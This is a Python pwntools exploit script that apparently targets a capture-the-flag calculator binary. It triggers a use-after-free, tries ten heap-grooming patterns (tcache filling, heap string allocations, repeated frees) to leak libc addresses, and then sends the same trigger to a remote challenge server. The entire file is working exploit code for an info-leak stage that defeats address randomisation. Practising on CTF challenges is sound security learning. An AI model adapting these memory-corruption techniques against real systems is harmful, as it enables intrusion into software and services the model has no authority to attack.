#!/usr/bin/env python3
"""
Try various approaches to get libc leak
"""
from pwn import *

context.log_level = 'error'

def to_unsigned(val, bits=128):
    if val < 0:
        return val + (1 << bits)
    return val

def conn():
    return process('./calc/chall')

def send_expr(p, expr, timeout=3):
    try:
        p.recvuntil(b'Enter expression (or quit): ', timeout=timeout)
        p.sendline(expr.encode() if isinstance(expr, str) else expr)
        line = p.recvline(timeout=timeout)
        if b'Result = ' in line:
            return int(line.split(b'Result = ')[1].strip().decode())
        return None
    except:
        return None

def reset(p):
    try:
        p.recvuntil(b'Enter expression (or quit): ', timeout=2)
        p.sendline(b'reset')
    except:
        pass

def test_pattern(desc, setup_fn):
    """Test a specific setup pattern for libc leak"""
    p = conn()

    setup_fn(p)

    # Trigger UAF
    target = 77777
    send_expr(p, str(target))
    r = send_expr(p, f"1+2+{target}")

    p.close()

    if r and r != (3 + target):
        leaked = to_unsigned(r - 3, 128)
        low = leaked & ((1 << 64) - 1)
        high = (leaked >> 64) & ((1 << 64) - 1)

        is_libc_low = 0x7f0000000000 <= low <= 0x7fffffffffff
        is_libc_high = 0x7f0000000000 <= high <= 0x7fffffffffff

        status = ""
        if is_libc_low:
            status = " LIBC_LOW!"
        if is_libc_high:
            status = " LIBC_HIGH!"

        print(f"{desc}: Low={hex(low)[:16]} High={hex(high)[:16]}{status}")
        return is_libc_low or is_libc_high
    else:
        print(f"{desc}: No corruption")
        return False

def main():
    print("Testing various patterns for libc leak...")
    print()

    # Test 1: Many resets to fill tcache
    def setup_many_resets(p):
        for i in range(10):
            send_expr(p, str(1000 + i))
            reset(p)

    test_pattern("After 10 reset cycles", setup_many_resets)

    # Test 2: Fill tcache bin for specific size
    def setup_fill_tcache(p):
        for i in range(8):
            send_expr(p, str(1000 + i))
            send_expr(p, f"1+2+{1000+i}")  # Trigger UAF to free 0x30 chunks
            reset(p)

    test_pattern("After filling tcache", setup_fill_tcache)

    # Test 3: Large number of entries before trigger
    def setup_many_entries(p):
        for i in range(100):
            send_expr(p, str(10000 + i))

    test_pattern("After 100 entries", setup_many_entries)

    # Test 4: Add entries that create string allocations
    def setup_long_strings(p):
        for i in range(20):
            # Use expressions that create ~20 char keys
            long_key = "1234567890" + str(1000 + i)  # ~14 chars, still SSO
            send_expr(p, long_key)

    test_pattern("After long string keys", setup_long_strings)

    # Test 5: Very long strings to force heap allocation
    def setup_heap_strings(p):
        for i in range(10):
            # 20+ chars forces heap allocation
            long_key = "12345678901234567890" + str(i)
            send_expr(p, long_key)

    test_pattern("After heap string keys", setup_heap_strings)

    # Test 6: Nested expressions
    def setup_nested(p):
        send_expr(p, "1")
        send_expr(p, "2")
        send_expr(p, "3")
        send_expr(p, "1+2")
        send_expr(p, "2+3")
        send_expr(p, "1+2+3")

    test_pattern("After nested expressions", setup_nested)

    # Test 7: Multiplication to create large numbers
    def setup_large_nums(p):
        for i in range(5):
            send_expr(p, f"{10**15 + i}")

    test_pattern("After large numbers", setup_large_nums)

    # Test 8: Division operations
    def setup_division(p):
        for i in range(10):
            send_expr(p, f"{1000000 + i}/{i + 1}")

    test_pattern("After divisions", setup_division)

    # Test 9: Complex nested operations
    def setup_complex(p):
        for i in range(5):
            send_expr(p, f"1+2*3+4*5+{i}")

    test_pattern("After complex expressions", setup_complex)

    # Test 10: Multiple UAFs in sequence
    def setup_multi_uaf(p):
        for i in range(5):
            target = 50000 + i
            send_expr(p, str(target))
            send_expr(p, f"1+2+{target}")

    test_pattern("After multiple UAFs", setup_multi_uaf)

    print()
    print("Testing on remote...")
    print()

    # Remote test
    try:
        p = remote('34.162.229.67', 5000)

        target = 77777
        p.recvuntil(b'Enter expression (or quit): ')
        p.sendline(str(target).encode())
        p.recvline()

        p.recvuntil(b'Enter expression (or quit): ')
        p.sendline(f"1+2+{target}".encode())
        result = p.recvline()

        if b'Result = ' in result:
            r = int(result.split(b'Result = ')[1].strip().decode())
            if r != (3 + target):
                leaked = to_unsigned(r - 3, 128)
                low = leaked & ((1 << 64) - 1)
                high = (leaked >> 64) & ((1 << 64) - 1)
                print(f"Remote: Low={hex(low)} High={hex(high)}")

                if 0x7f0000000000 <= low <= 0x7fffffffffff:
                    print("  LOW IS LIBC!")
                if 0x7f0000000000 <= high <= 0x7fffffffffff:
                    print("  HIGH IS LIBC!")

        p.close()
    except Exception as e:
        print(f"Remote test failed: {e}")

if __name__ == '__main__':
    main()
